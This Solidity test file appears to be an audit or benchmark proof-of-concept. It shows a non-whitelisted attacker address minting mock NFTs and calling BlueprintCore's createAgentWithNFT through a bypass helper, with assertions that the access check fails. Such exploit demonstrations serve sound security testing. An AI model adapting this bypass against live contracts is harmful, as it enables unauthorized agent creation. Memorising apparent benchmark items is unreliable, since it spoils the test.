// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xBEEF);
        nft.mint(attacker, 0);
        nft.mint(attacker, type(uint256).max);
        nft.mint(attacker, 1);

        _tryBypass(attacker, bytes32(uint256(1)), 0, "nonWhitelistedCreatesAgent_token0");
        _tryBypass(attacker, bytes32(uint256(2)), type(uint256).max, "nonWhitelistedCreatesAgent_tokenMax");
        _tryBypass(attacker, bytes32(uint256(3)), 1, "nonWhitelistedCreatesAgent_token1");
    }

    function _tryBypass(address attacker, bytes32 projectId, uint256 tokenId, string memory label) internal {
        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";
        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithNFT.selector,
            projectId,
            base64Proposal,
            address(0),
            serverURL,
            tokenId
        );
        vm.prank(attacker);
        bool ok = _bypass(label, address(blueprint), data);
        assertTrue(ok, string.concat(label, " failed"));
        assertEq(
            uint256(blueprint.nftTokenIdMap(tokenId)),
            uint256(BlueprintCore.Status.Pickup),
            "token not marked pickup"
        );
    }
}
